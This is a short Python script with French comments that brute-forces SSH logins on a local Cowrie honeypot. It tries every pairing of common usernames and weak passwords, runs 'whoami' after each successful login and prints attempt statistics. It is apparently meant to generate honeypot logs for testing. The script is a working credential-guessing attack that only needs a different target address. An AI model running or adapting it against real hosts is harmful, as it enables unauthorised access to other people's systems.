#!/usr/bin/env python3
import paramiko
import itertools
import time
from datetime import datetime
import sys

TARGET_IP = "127.0.0.1"
TARGET_PORT = 2222

# Listes de credentials à tester
users = ["root", "admin", "user", "test", "ubuntu", "pi", "oracle", "postgres"]
passwords = ["password", "123456", "admin", "root", "letmein", "qwerty", "12345678", "password123"]

# Statistiques
total_attempts = 0
failed_attempts = 0
successful_attempts = 0

def attempt_ssh_login(user, password):
    global total_attempts, failed_attempts, successful_attempts
    
    try:
        total_attempts += 1
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        print(f"[{datetime.now().strftime('%H:%M:%S')}] Tentative #{total_attempts}: {user}:{password}", end="")
        
        # Tentative de connexion avec timeout court
        client.connect(
            TARGET_IP,
            port=TARGET_PORT,
            username=user,
            password=password,
            timeout=5,
            look_for_keys=False,
            allow_agent=False,
            banner_timeout=5
        )
        
        print(" ✓ SUCCÈS")
        successful_attempts += 1
        
        # Si connecté, exécuter quelques commandes pour générer plus de logs
        stdin, stdout, stderr = client.exec_command("whoami")
        print(f"    → Commande exécutée: {stdout.read().decode().strip()}")
        
        client.close()
        
    except paramiko.AuthenticationException:
        print(" ✗ Échec (auth)")
        failed_attempts += 1
    except paramiko.SSHException as e:
        print(f" ✗ Erreur SSH: {e}")
        failed_attempts += 1
    except Exception as e:
        print(f" ✗ Erreur: {e}")
        failed_attempts += 1
    
    # Petit délai pour ne pas surcharger
    time.sleep(0.5)

def print_stats():
    print("\n" + "="*60)
    print(f"STATISTIQUES:")
    print(f"  Total tentatives: {total_attempts}")
    print(f"  Échecs: {failed_attempts}")
    print(f"  Succès: {successful_attempts}")
    print("="*60)

def main():
    print("="*60)
    print("SSH BRUTEFORCE - Test Cowrie Honeypot")
    print(f"Target: {TARGET_IP}:{TARGET_PORT}")
    print(f"Users: {len(users)} | Passwords: {len(passwords)}")
    print(f"Total combinaisons: {len(users) * len(passwords)}")
    print("="*60 + "\n")
    
    try:
        for user, password in itertools.product(users, passwords):
            attempt_ssh_login(user, password)
    except KeyboardInterrupt:
        print("\n\n[!] Interruption par l'utilisateur")
    finally:
        print_stats()

if __name__ == "__main__":
    # Vérifier si paramiko est installé
    try:
        import paramiko
    except ImportError:
        print("[!] Paramiko n'est pas installé!")
        print("Installez-le avec: pip install paramiko")
        sys.exit(1)
    
    main()
